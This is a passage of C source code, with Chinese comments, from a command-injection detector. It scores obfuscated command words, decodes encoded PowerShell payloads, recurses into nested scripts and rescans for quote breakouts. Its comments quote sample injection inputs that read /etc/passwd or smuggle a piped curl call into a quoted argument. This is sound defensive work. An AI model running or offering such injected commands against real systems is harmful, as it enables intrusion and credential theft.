    if (!var_expand(st, src, slen, flags, vb, sizeof vb, &vl)) return false;
    st->syntax |= CMDI_SYN_VAR_EXPAND;
    eval_cmd_word(st, vb, (uint16_t)vl,
                  (uint16_t)(flags & ~(CMP_WF_VAR | CMP_WF_VAR_ONLY)),
                  wobf, true, NULL, 0);
    return true;
}

/* 转义未知命令词是否纯字母（排除 URL/路径/代码片段类自然文本） */
static bool obf_escape_word_ok(const char *w, uint16_t len) {
    if (len < 3 || len > 16) return false;
    if (memchr(w, ':', len) || memchr(w, '/', len) || memchr(w, '.', len)) return false;
    for (uint16_t k = 0; k < len; k++)
        if (!isalpha((unsigned char)w[k])) return false;
    return true;
}

/* 强混淆证据：ANSI-C 解码、>=2 处引号拼接、或 >=2 个转义序列 */
static bool obf_strong_simple(const char *w, uint16_t len, uint16_t flags, uint8_t wobf) {
    if ((wobf & OBF_ANSI_C) != 0) return true;
    if ((wobf & OBF_QUOTE_SPLIT) != 0 && (flags & CMP_WF_QSPLIT2) != 0) return true;
    return (wobf & OBF_ESCAPE) != 0 && (flags & CMP_WF_ESC2) != 0 &&
           obf_escape_word_ok(w, len);
}

/* 引号拆分判据要求“像命令名”：仅允许命令名常见字符，且字母占比过半 */
static bool obf_quote_cmdlike(const char *w, uint16_t len) {
    if (len < 3 || len > 32) return false;
    uint16_t alpha = 0;
    for (uint16_t k = 0; k < len; k++) {
        unsigned char ch = (unsigned char)w[k];
        if ((ch >= 'a' && ch <= 'z') || (ch >= 'A' && ch <= 'Z')) alpha++;
        else if (!((ch >= '0' && ch <= '9') || ch == '_' || ch == '-' ||
                   ch == '.' || ch == '/')) return false;
    }
    return (uint16_t)(alpha * 2u) >= len;
}

static bool obf_cmd_strong(const char *w, uint16_t len, uint16_t flags, uint8_t wobf) {
    if (!obf_strong_simple(w, len, flags, wobf)) return false;
    /* 以 ':' 结尾的引号词多为代码标签/映射键（case 'a':、{"k":...}），不作混淆命令判据 */
    if (w[len - 1] == ':') return false;
    if ((wobf & OBF_QUOTE_SPLIT) && !(wobf & OBF_ANSI_C)) return obf_quote_cmdlike(w, len);
    return true;
}

/* 未知命令：混淆证据加分 + 记录未知命令态（后续实参累积敏感证据） */
static void eval_unknown_cmd_word(EvalState *st, const char *w, uint16_t len,
                                  uint16_t flags, uint8_t wobf) {
    /* 规则表外命令：仅强混淆证据下加分（阈值来自规则包头 syntax_params），
     * 但代码执行原语的方法式调用（io.popen / os.system）不看混淆证据。 */
    if (is_code_exec_sink(w, len))
        raise_candidate(st, 70, "CODE_EXEC_SINK", w, len, CAT_EXEC_INTERP);
    if (st->escaped && obf_cmd_strong(w, len, flags, wobf))
        raise_candidate(st, CMDI_PARAM_OBF_CMD(st->hdr),
                        "ESCAPED_OBFUSCATED_UNKNOWN_CMD", w, len, CAT_NONE);

    /* 规则表外命令：记录未知命令态；后续实参累积敏感证据（系统路径/URL/临时路径），
     * 在 flush_unit 按是否处于已执行上下文（分隔符后/替换内/嵌套脚本）结算。 */
    st->cur_unknown = true;
    st->cur_cat = CAT_NONE;
    st->cmd_caps = 0;
    st->arg_facts = 0;
    st->pipe_out_len = 0;
    reset_flow(st);
    st->unk_name_ok = unknown_name_ok(w, len);
    st->glob_cmd = (flags & CMP_WF_GLOB) != 0 && w[0] == '/' && st->unk_name_ok;
    st->unk_tier = 0;
    st->unk_script_next = false;
    uint16_t nl = len < sizeof(st->unk_name) - 1 ? len : (uint16_t)(sizeof(st->unk_name) - 1);
    memcpy(st->unk_name, w, nl);
    st->unk_name[nl] = '\0';
    st->unk_name_len = (uint8_t)nl;
}

static void eval_cmd_word(EvalState *st, const char *w, uint16_t len, uint16_t flags,
                          uint8_t wobf, bool isvar, const char *raw, uint16_t rawlen) {
    st->var_cmd = false;
    if (eval_cmd_var_propagate(st, w, len, flags, wobf, raw, rawlen)) return;
    if (len == 0) {
        if (flags & CMP_WF_VAR) st->var_cmd = true; /* $CMD / %COMSPEC% 等：等参数证据 */
        return;
    }
    if (handle_brace_cmd(st, w, len)) return;
    if (len == 1 && (w[0] == '{' || w[0] == '}') &&
        !(flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE))) return;

    /* 命令位上的带引号内嵌 shell 片段（如 JSON 中 `,"; cat /etc/passwd;"` 被粘连成词） */
    try_quoted_shell_fragment(st, w, len,
                              (flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE | CMP_WF_QSPLIT)) != 0);

    const uint32_t feat = st->hdr->feat_flags;
    if ((flags & CMP_WF_WINVAR) && (feat & CMDI_FEAT_WIN_VAR)) st->syntax |= CMDI_SYN_WIN_VAR;

    /* 变量拼接 / ANSI 解码后的命令名还原（由特征开关控制） */
    bool splice = isvar && (flags & CMP_WF_ANSI_C) == 0;
    bool ansi   = (flags & CMP_WF_ANSI_C) != 0;
    if (cmd_feat_allows(feat, splice, ansi)) {
        bool name_obf = false;
        const CmdiSlot *slot = eval_resolve_cmd(st, w, len, flags, splice, ansi, &name_obf);
        if (slot) {
            start_unit(st, slot, false, name_obf);
            return;
        }
    }
    eval_unknown_cmd_word(st, w, len, flags, wobf);
}

/* 参数位变量常量传播：arg 位 $VAR/${VAR} 若在栈上常量表内，还原为赋值字面量再分类
 * （x=/etc/passwd; cat $x 与 cat /etc/passwd 等价） */
static bool arg_var_expand(EvalState *st, const char **pw, uint16_t *plen, uint16_t *pflags,
                           uint8_t *pwobf, bool *pisvar, const char *raw, uint16_t rawlen,
                           char *vb, size_t vbsz) {
    if (!(*pflags & CMP_WF_VAR)) return false;
    size_t vl = 0;
    const char *src = (raw && rawlen) ? raw : *pw;
    uint16_t slen = (raw && rawlen) ? rawlen : *plen;
    if (!var_expand(st, src, slen, *pflags, vb, vbsz, &vl)) return false;
    st->syntax |= CMDI_SYN_VAR_EXPAND;
    *pw = vb;
    *plen = (uint16_t)vl;
    *pflags = (uint16_t)(*pflags & ~(CMP_WF_VAR | CMP_WF_VAR_ONLY));
    *pwobf = word_obf(*pflags);
    *pisvar = false;
    return true;
}

/* 未知命令敏感实参的快速预筛：仅 '/'、盘符或 http(s):// 开头的实参才可能敏感 */
static bool arg_maybe_sensitive(const char *w, uint16_t len) {
    if (w[0] == '/') return true;
    if (len >= 3 && isalpha((unsigned char)w[0]) && w[1] == ':' &&
        (w[2] == '\\' || w[2] == '/')) return true;
    if (len >= 7 && cmdi_ci_eq(w, "http://", 7)) return true;
    return len >= 8 && cmdi_ci_eq(w, "https://", 8);
}

static void unknown_arg_accum(EvalState *st, const char *w, uint16_t len, bool isvar) {
    uint8_t at = classify_arg(w, len, isvar);
    uint8_t t = unknown_arg_tier(w, len, at);
    uint8_t flr = arg_tier_floor(w, len, at);
    if (flr > t) t = flr;
    if (t > st->unk_tier) st->unk_tier = t;
}

static void unknown_arg_script(EvalState *st, const char *w, uint16_t len) {
    if (w[0] == '-' && len > 1) return;
    st->unk_script_next = false;
    if (st->depth >= CMDI_MAX_NEST_DEPTH) return;
    cmdi_result_t sub;
    eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
    if (sub.score >= 60) merge_sub_result(st, &sub, w, len, "UNKNOWN_CMD_SCRIPT_ARG");
}

/* 无命令上下文（未知命令 / 变量命令）的实参处理 */
static void eval_unknown_arg(EvalState *st, const char *w, uint16_t len, bool isvar) {
    if (st->cur_unknown) {
        if (st->unk_script_next) {
            unknown_arg_script(st, w, len);
        } else if (is_script_opt(w, len)) {
            st->unk_script_next = true;
        } else if (st->unk_name_ok && len >= 3 && !isvar && arg_maybe_sensitive(w, len)) {
            /* 快筛：仅以 '/'、盘符、http(s):// 开头的实参才可能是敏感目标，避免对普通词做完整分类 */
            unknown_arg_accum(st, w, len, isvar);
        }
        return;
    }
    if (st->var_cmd && (st->hdr->feat_flags & CMDI_FEAT_VAR_CMD)) {
        /* 变量命令需“敏感实参”作证：系统路径 / 执行开关 / URL；
         * 纯变量参数（$x $y 数学式）不构成命令注入证据 */
        uint8_t at = classify_arg(w, len, isvar);
        if (at == ARG_PATH_SYS || at == ARG_OPT_EXEC || at == ARG_URL_IP) {
            st->syntax |= CMDI_SYN_VAR_CMD;
            raise_candidate(st, 95, "VARIABLE_COMMAND", NULL, 0, CAT_NONE);
        }
    }
}

/* -enc 载荷：base64（UTF-16LE 自动转换）解码后递归检测 */
static void arg_encoded_payload(EvalState *st, const char *w, uint16_t len) {
    st->pending_decode = false;
    uint8_t maxd = CMDI_PARAM_DECODE_DEPTH(st->hdr);
    if (!(st->hdr->feat_flags & CMDI_FEAT_BASE64_ENC) || maxd == 0 || (w[0] == '-' && len > 1))
        return;
    if (st->decode_depth >= maxd) {
        st->syntax |= CMDI_SYN_DECODE_DEPTH;
        return;
    }
    char dec[768];
    size_t dl = b64_decode_text(w, len, dec, sizeof dec);
    if (dl == 0) return;
    st->syntax |= CMDI_SYN_BASE64;
    if (st->depth >= CMDI_MAX_NEST_DEPTH) return;
    cmdi_result_t sub;
    eval_stream(st->rs, dec, dl, &sub, st->depth + 1, true, st->decode_depth + 1);
    merge_sub_result(st, &sub, w, len, "DECODED_ENCODED_COMMAND");
}

/* PowerShell 编码命令开关与待解码载荷；返回 true 表示已处理 */
static bool arg_encoded_block(EvalState *st, const char *w, uint16_t len) {
    if (st->cur_cat == CAT_EXEC_INTERP && is_powershell(st, st->cur_cmd) &&
        is_powershell_encoded_opt(w, len)) {
        raise_candidate(st, CMDI_PARAM_ENCODED(st->hdr), "ENCODED_POWERSHELL_COMMAND",
                        w, len, CAT_EXEC_INTERP);
        st->pending_decode = true;
        st->pending_script = false;
        return true;
    }
    if (st->pending_decode) {
        arg_encoded_payload(st, w, len);
        return true;
    }
    return false;
}

/* 脚本串递归解析（sh -c / cmd /c / powershell -Command / eval / awk '...' …） */
static void arg_script_payload(EvalState *st, const char *w, uint16_t len) {
    st->pending_script = false;
    st->cur_has_script = true;
    if (st->depth < CMDI_MAX_NEST_DEPTH) {
        cmdi_result_t sub;
        eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
        merge_sub_result(st, &sub, w, len, "NESTED_SCRIPT_CHAIN");
    } else {
        raise_candidate(st, 130, "NESTED_SCRIPT_DEPTH_LIMIT", w, len, st->cur_cat);
    }
}

/* 解释器 -c/-e/-Command 等脚本开关：开关自身仍按参数定级，下一个非选项参数才是脚本串 */
static void arg_script_block(EvalState *st, const char *w, uint16_t len) {
    bool is_sw = false;
    if (st->cur_cat == CAT_EXEC_INTERP && is_script_opt(w, len)) {
        st->pending_script = true;
        is_sw = true;
    }
    if (!is_sw && st->pending_script && !(w[0] == '-' && len > 1))
        arg_script_payload(st, w, len);
}

/* 包装器解包：env/sudo/xargs/nohup/timeout/wmic/... 的参数若为命令则二次识别 */
static bool arg_wrapper_unwrap(EvalState *st, const char *w, uint16_t len,
                               uint16_t flags, bool isvar) {
    char norm[64];
    size_t nl = 0;
    if (!normalize_cmd(w, len, norm, sizeof norm, &nl)) return false;
    const CmdiSlot *slot = cmdi_rs_lookup(st->rs, norm, nl);
    if (!slot || slot->category == CAT_EXEC_DIRECT) return false;
    bool name_obf = isvar || (flags & (CMP_WF_ANSI_C | CMP_WF_QSPLIT)) != 0;
    flush_unit(st);
    start_unit(st, slot, true, name_obf);
    return true;
}

/* 普通参数定级：取该命令表中对应参数类型的 2-bit 档位最大值（不累加） */
static void arg_add_tier(EvalState *st, const char *w, uint16_t len, bool isvar) {
    uint8_t at = classify_arg(w, len, isvar);
    st->arg_facts |= fact_of_arg(w, len, at);
    uint8_t tier = tier_of(st->cur_cmd, at);
    uint8_t flr = arg_tier_floor(w, len, at);
    if (flr > tier) tier = flr;
    if (tier > st->max_tier) st->max_tier = tier;
}

static void eval_arg_word(EvalState *st, const char *w, uint16_t len, uint16_t flags,
                          uint8_t wobf, bool isvar, const char *raw, uint16_t rawlen) {
    char vb[CMDI_WBUF];
    arg_var_expand(st, &w, &len, &flags, &wobf, &isvar, raw, rawlen, vb, sizeof vb);
    if (is_locally_suppressed(w, len, st, wobf)) return;
    if (wobf) st->global_obf |= wobf;
    if ((flags & CMP_WF_WINVAR) && (st->hdr->feat_flags & CMDI_FEAT_WIN_VAR))
        st->syntax |= CMDI_SYN_WIN_VAR;

    /* 语义事实层：管道字面量累积 + 解码器识别（base64/xxd/openssl/内联解码脚本） */
    if (st->cur_cmd) {
        pipe_append(st, w, len);
        decoder_note_arg(st, w, len);
    }

    /* 代码执行原语的方法式调用（Lua io.popen / Python os.system / Node child_process.exec）：
     * 任意词位出现即计分（含已知命令的参数位，如 APISIX Lua script） */
    if (is_code_exec_sink(w, len))
        raise_candidate(st, 70, "CODE_EXEC_SINK", w, len, CAT_EXEC_INTERP);

    /* 运行期转义构造（printf '\NNN' / echo -e "\xHH"）与引号内外壳片段 */
    eval_escaped_construct(st, w, len);
    try_quoted_shell_fragment(st, w, len, (flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE)) != 0);

    if (!st->cur_cmd) {
        eval_unknown_arg(st, w, len, isvar);
        return;
    }
    if (arg_encoded_block(st, w, len)) return;
    arg_script_block(st, w, len);
    if (st->cur_cat == CAT_EXEC_DIRECT && !(w[0] == '-' && len > 1) &&
        arg_wrapper_unwrap(st, w, len, flags, isvar))
        return;
    arg_add_tier(st, w, len, isvar);
}

/* ---------- 解析器回调 ---------- */
static inline void boundary(EvalState *st, bool pipe) {
    flush_unit(st);
    if (pipe) {
        st->pipe_in_len = st->pipe_out_len; /* 管道输出成为下游输入字面量 */
        st->pipe_out_len = 0;
    } else {
        st->pipe_in_len = 0;                /* 非管道分隔（; && || 换行 关键字）清空 */
        st->pipe_out_len = 0;
    }
    st->escaped = true;
}
static void ev_list_sep(void *ctx, uint8_t kind) { (void)kind; boundary((EvalState *)ctx, false); }
static void ev_pipe(void *ctx) { boundary((EvalState *)ctx, true); }
static void ev_sub_open(void *ctx, uint8_t kind) {
    EvalState *st = (EvalState *)ctx;
    /* 仅当替换处于“会被执行”的上下文才计加分：位于另一命令的参数位（cur_cmd 存活）、
     * 处于分隔符/关键字之后（escaped），或整段输入本身即以替换开头（尚未见过任何词）。
     * 自然语言中引用的 `cmd`（如 “The `cat` command …”）不计入。 */
    bool active = st->cur_cmd != NULL || st->escaped || !st->seen_word;
    boundary(st, false);
    if (kind == 1 && active) st->sub_depth++;
}

static void ev_sub_close(void *ctx, uint8_t kind) {
    EvalState *st = (EvalState *)ctx;
    boundary(st, false);
    if (kind == 1 && st->sub_depth > 0) st->sub_depth--;
}

static void ev_keyword(void *ctx, const char *kw, uint16_t len) {
    EvalState *st = (EvalState *)ctx;
    (void)kw; (void)len;
    boundary(st, false);
    if (st->hdr->feat_flags & CMDI_FEAT_KEYWORDS) st->syntax |= CMDI_SYN_KEYWORD;
}

static void ev_assign(void *ctx, const char *text, uint16_t len, uint16_t flags) {
    EvalState *st = (EvalState *)ctx;
    (void)flags;
    if (st->hdr->feat_flags & CMDI_FEAT_KEYWORDS) st->syntax |= CMDI_SYN_ASSIGN;
    /* 赋值前缀不占命令位；字面量赋值写入栈上短变量常量表，供后续 $NAME 传播 */
    var_store(st, text, len);
    /* 其值中的命令替换已由解析器递归触发 */
}

static void ev_word(void *ctx, const char *w, uint16_t len, uint16_t flags, uint8_t pos,
                    const char *raw, uint16_t rawlen) {
    EvalState *st = (EvalState *)ctx;
    st->seen_word = true;
    if (flags & CMP_WF_IFS) { st->global_obf |= OBF_IFS_ABUSE; return; }
    uint8_t wobf = word_obf(flags);
    if ((flags & CMP_WF_GLOB) && len > 0 && w[0] == '/') wobf |= OBF_GLOB_PATH;
    bool isvar = (flags & CMP_WF_VAR) != 0;

    if (pos == CMP_POS_CMD) eval_cmd_word(st, w, len, flags, wobf, isvar, raw, rawlen);
    else                     eval_arg_word(st, w, len, flags, wobf, isvar, raw, rawlen);
}

static void ev_heredoc(void *ctx, const char *text, size_t len) {
    EvalState *st = (EvalState *)ctx;
    /* 仅解释器从 stdin 读脚本时把 heredoc 体当脚本递归；cat/tee 等数据体忽略（避免把文档当命令） */
    if (!st->cur_cmd || st->cur_cat != CAT_EXEC_INTERP || len == 0) return;
    if (st->depth >= CMDI_MAX_NEST_DEPTH) return;
    if (len > 8192) len = 8192;
    cmdi_result_t sub;
    eval_stream(st->rs, text, len, &sub, st->depth + 1, true, st->decode_depth);
    if (sub.score >= 60)
        merge_sub_result(st, &sub, text, (uint16_t)len, "HEREDOC_SCRIPT");
}

static void ev_redirect(void *ctx, const char *w, uint16_t len, uint16_t flags, uint8_t op) {
    EvalState *st = (EvalState *)ctx;
    if (flags & CMP_WF_IFS) { st->global_obf |= OBF_IFS_ABUSE; return; }
    uint8_t wobf = word_obf(flags);
    if (wobf) st->global_obf |= wobf;
    /* here-string 送入解释器 stdin 即作为脚本执行（bash<<<"cat /etc/passwd"） */
    if (op == CMP_RD_HERE_STR && st->cur_cmd && st->cur_cat == CAT_EXEC_INTERP) {
        if (st->depth < CMDI_MAX_NEST_DEPTH) {
            cmdi_result_t sub;
            eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
            if (sub.score >= 60) merge_sub_result(st, &sub, w, len, "HERESTRING_SCRIPT");
        }
        return;
    }
    bool isvar = (flags & CMP_WF_VAR) != 0;
    uint8_t at = classify_arg(w, len, isvar);
    uint8_t floor_t = redir_tier_floor(at);
    if (st->cur_cmd) {
        st->arg_facts |= fact_of_arg(w, len, at);
        uint8_t tier = tier_of(st->cur_cmd, at);
        if (floor_t > tier) tier = floor_t;
        if (tier > st->max_tier) st->max_tier = tier;
    } else {
        if (st->pending_arg_cnt < 4) st->pending_arg_types[st->pending_arg_cnt++] = at;
        if (floor_t > st->pending_tier_floor) st->pending_tier_floor = floor_t;
    }
}

static void ev_overflow(void *ctx, uint8_t why) {
    EvalState *st = (EvalState *)ctx;
    (void)why;
    st->depth_overflow = true;
}

/* ==================== 公共评估入口 ==================== */
static void score_to_level(cmdi_result_t *o) {
    if (o->score >= SCORE_CRIT)        o->level = CMDI_LVL_CRITICAL;
    else if (o->score >= SCORE_HIGH)   o->level = o->obfusc ? CMDI_LVL_CRITICAL : CMDI_LVL_HIGH;
    else if (o->score >= SCORE_MEDIUM) o->level = CMDI_LVL_MEDIUM;
    else if (o->score > 0)             o->level = CMDI_LVL_LOW;
    else { o->level = CMDI_LVL_NONE; o->reason = NULL; }
}

/* 整段输入是否为单个裸命令词（忽略首尾空白；不含空白/分隔符/引号/变量/通配/路径分隔等
 * shell 语法字符——路径尾段 basename 撞命令名如 /api/v1/users/id 不算裸命令） */
static bool sole_token_input(const char *s, size_t len) {
    size_t a = 0, b = len;
    while (a < b && (s[a] == ' ' || s[a] == '\t' || s[a] == '\n' || s[a] == '\r')) a++;
    while (b > a && (s[b - 1] == ' ' || s[b - 1] == '\t' || s[b - 1] == '\n' || s[b - 1] == '\r')) b--;
    if (a >= b) return false;
    for (size_t i = a; i < b; i++) {
        unsigned char c = (unsigned char)s[i];
        if (c <= 0x20 || c == 0x7F) return false;
        if (strchr(";|&$`()<>\"'\\*?[]{}~#=/:", (int)c) != NULL) return false;
    }
    return true;
}

static void eval_stream(const cmdi_ruleset_t *rs, const char *s, size_t len,
                        cmdi_result_t *out, int depth, bool force_escaped, int decode_depth) {
    memset(out, 0, sizeof *out);
    if (!rs || !s || len == 0) return;

    EvalState st;
    memset(&st, 0, sizeof st);
    st.rs = rs;
    st.hdr = cmdi_hdr(rs);
    st.out = out;
    st.depth = depth;
    st.decode_depth = decode_depth;
    st.has_escapement = scan_has_escapement(s, len);
    st.escaped = force_escaped;
    st.prev_cat = CAT_NONE;
    st.sole_input = sole_token_input(s, len);

    static const CmdiParserOps OPS = {
        ev_list_sep, ev_pipe, ev_sub_open, ev_sub_close,
        ev_word, ev_redirect, ev_keyword, ev_assign, ev_heredoc, ev_overflow
    };
    (void)cmdi_parse(s, len, &OPS, &st, depth);
    if (!st.depth_overflow) flush_unit(&st); /* 结算最后一个简单命令 */

    if (st.depth_overflow) {
        out->score = SCORE_CRIT;
        out->reason = "SUBSHELL_DEPTH_OVERFLOW";
        out->obfusc |= OBF_DEPTH_DOS;
    }
    out->obfusc |= st.global_obf;
    out->syntax |= st.syntax;
    if (out->score > 0 && out->reason == NULL) out->reason = "CMD_ARG_MATRIX_MATCH";
    score_to_level(out);
}

/* 引号逃逸重扫：payload 用引号跳出应用层包裹（cmd 'INPUT'，INPUT="aaaa'|curl host|'"）时，
 * 引号之后的片段在真实 shell 中处于命令上下文。仅在顶层入口尝试：
 * 找到“引号后（可跳过空白）紧跟分隔符/替换”的位置，从该元字符起按已转义上下文重扫后缀。 */
/* 引号后是否紧跟命令分隔符/命令替换元字符 */
static bool quote_breakout_meta(const char *s, size_t len, size_t j) {
    if (j >= len) return false;
    char c = s[j];
    if (c == ';' || c == '|' || c == '&' || c == '`') return true;
    return c == '$' && j + 1 < len && s[j + 1] == '(';
}

static void quote_breakout_merge(cmdi_result_t *out, const cmdi_result_t *sub) {
    if (sub->score < 60 || sub->score <= out->score) return;
    uint8_t obf = out->obfusc;
    uint16_t syn = out->syntax;
    *out = *sub;
    out->obfusc |= obf;
    out->syntax |= syn;
    out->reason = "QUOTE_BREAKOUT_CONTEXT";
    score_to_level(out);
}

static void eval_quote_breakout(const cmdi_ruleset_t *rs, const char *s, size_t len, cmdi_result_t *out) {
    size_t i = 0;
    int tried = 0;
    /* 候选位置上限 8：每个候选对后缀重扫一次（O(n)），防止重复引号输入退化为 O(k*n) CPU 放大；
     * 首个候选的后缀已覆盖其后全部内容，后续候选仅用于前面的孤立引号掩盖了后续 payload 的情形。 */
    while (i < len && tried < 8) {
        const char *p1 = (const char *)memchr(s + i, '\'', len - i);
        const char *p2 = (const char *)memchr(s + i, '"', len - i);
        if (!p1 && !p2) break;
        const char *q = (!p2 || (p1 && p1 < p2)) ? p1 : p2;
        i = (size_t)(q - s);
        size_t j = i + 1;
        while (j < len && (s[j] == ' ' || s[j] == '\t')) j++;
        if (quote_breakout_meta(s, len, j)) {
            tried++;
            cmdi_result_t sub;
            eval_stream(rs, s + j, len - j, &sub, 1, true, 0);
            quote_breakout_merge(out, &sub);
        }
        i++;
    }
}

void cmdi_eval(const cmdi_ruleset_t *rs, const char *input, size_t len, cmdi_result_t *out) {
    if (!out) return;
    if (!rs || !input || len == 0) { memset(out, 0, sizeof *out); return; }
    eval_stream(rs, input, len, out, 0, false, 0);
    if (out->score < SCORE_HIGH && scan_has_escapement(input, len))
        eval_quote_breakout(rs, input, len, out);
}

const char *cmdi_level_name(cmdi_level_t level) {
    static const char *const N[] = {"NONE", "LOW", "MEDIUM", "HIGH", "CRITICAL"};
    return ((unsigned)level <= 4u) ? N[level] : "?";
}
